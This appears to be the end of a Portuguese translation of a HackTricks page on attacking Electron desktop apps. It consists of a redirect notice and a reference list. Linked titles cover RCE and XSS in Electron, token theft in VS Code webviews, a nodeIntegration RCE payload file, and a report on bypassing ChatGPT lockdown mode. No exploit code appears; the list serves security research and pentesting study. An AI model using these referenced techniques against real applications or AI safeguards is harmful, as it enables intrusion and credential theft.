Endereço publicado anteriormente para favoritos existentes: [Aplicativos desktop Electron](https://book.hacktricks.wiki/en/network-services-pentesting/pentesting-web/electron-desktop-apps/index.html#rce-xss--contextisolation). A rota da página inteira redireciona para cá; o fragmento histórico não é mantido.

## <span class="translation-source-anchor" id="references"></span>Referências

- [1] [Phishing e coleta de credenciais em aplicativos Electron](https://shabarkin.medium.com/unsafe-content-loading-electron-js-76296b6ac028)
- [2] [Leitura arbitrária de arquivos no aplicativo Facebook Messenger Desktop](https://medium.com/@renwa/facebook-messenger-desktop-app-arbitrary-file-read-db2374550f6d)
- [3] [Electron: abusando da falta de isolamento de contexto - CureCon (en)](https://speakerdeck.com/masatokinugawa/electron-abusing-the-lack-of-context-isolation-curecon-en?slide=8)
- [4] [Workshop de hacking de aplicativos desktop modernos com XSS e RCE](https://www.youtube.com/watch?v=xILfQGkLXQo&t=22s)
- [5] [awesome-electronjs-hacking - uma lista selecionada de recursos sobre a (in)segurança do Electron.js](https://github.com/doyensec/awesome-electronjs-hacking)
- [6] [Uso indevido das APIs do Electron: a primeira escolha de um atacante](https://blog.doyensec.com/2021/02/16/electron-apis-misuse.html)
- [7] [Payloads de RCE com nodeIntegration do Electron](https://7as.es/electron/nodeIntegration_rce.txt)
- [8] [RCE com 1 clique em aplicativos Electron](https://shabarkin.medium.com/1-click-rce-in-electron-applications-79b52e1fe8b8)
- [9] [Os perigos de shell.openExternal() do Electron - muitos caminhos para a execução remota de código](https://benjamin-altpeter.de/shell-openexternal-dangers/)
- [10] [Permita URLs arbitrárias, espere execução arbitrária de código](https://positive.security/blog/url-open-rce#windows-10-19042)
- [11] [Como obter RCE em uma famosa ferramenta de chat japonesa usando um recurso obsoleto do Electron](https://flatt.tech/research/posts/escaping-electron-isolation-with-obsolete-feature/)
- [12] [Discord Desktop - Execução remota de código](https://blog.electrovolt.io/posts/discord-rce/)
- [13] [Visual Studio Code - Execução remota de código no Modo Restrito (CVE-2021-43908)](https://blog.electrovolt.io/posts/vscode-rce/)
- [14] [Roubo de token do GitHub com um clique por meio da injeção de eventos de teclado no Webview do VS Code](https://blog.ammaraskar.com/github-token-stealing)
- [15] [Problema #319593 do VS Code: Webviews podem acionar atalhos de teclado arbitrários no workbench principal](https://github.com/microsoft/vscode/issues/319593)
- [16] [PR #319705 do VS Code: confirmar a abertura de notebooks e parar de aceitar o contexto installExtension fornecido pelo chamador](https://github.com/microsoft/vscode/pull/319705)
- [17] [PR #319813 do VS Code: bloquear o redespacho programático de eventos de tecla/clique em webviews de notebooks](https://github.com/microsoft/vscode/pull/319813)
- [18] [VS Code 1.89 / extensões de workspace local](https://code.visualstudio.com/updates/v1_89#_local-workspace-extensions)
- [19] [APPSEC Cali 2018 - MarkDoom: como hackeei todos os principais IDEs em 2 semanas](https://www.youtube.com/watch?v=a-YnG3Mx-Tg)
- [20] [ElectroVolt: comprometendo aplicativos desktop populares e descobrindo novas superfícies de ataque no Electron](https://www.youtube.com/watch?v=Tzo8ucHA5xw&list=PLH15HpR5qRsVKcKwvIl-AzGfRqKyx--zq&index=81)
- [21] [Segurança do Electron](https://www.electronjs.org/docs/latest/tutorial/security)
- [22] [webPreferences do BrowserWindow do Electron](https://www.electronjs.org/docs/latest/api/browser-window#new-browserwindowoptions)
- [23] [REA: faça engenharia reversa de qualquer coisa](https://github.com/morluto/rea)
- [24] [Reconstrução de artefatos JavaScript com REA](https://github.com/morluto/rea/blob/main/docs/javascript-artifact-reconstruction.md)
- [25] [Fluxos de trabalho de aplicativos JavaScript entre camadas com REA](https://github.com/morluto/rea/blob/main/docs/javascript-application-workflows.md)
- [26] [Check Point Research – Como contornar o modo de bloqueio do ChatGPT](https://research.checkpoint.com/2026/chatgpt-lockdown-mode-bypass-phishing-malware-delivery-and-silent-data-exfiltration/)
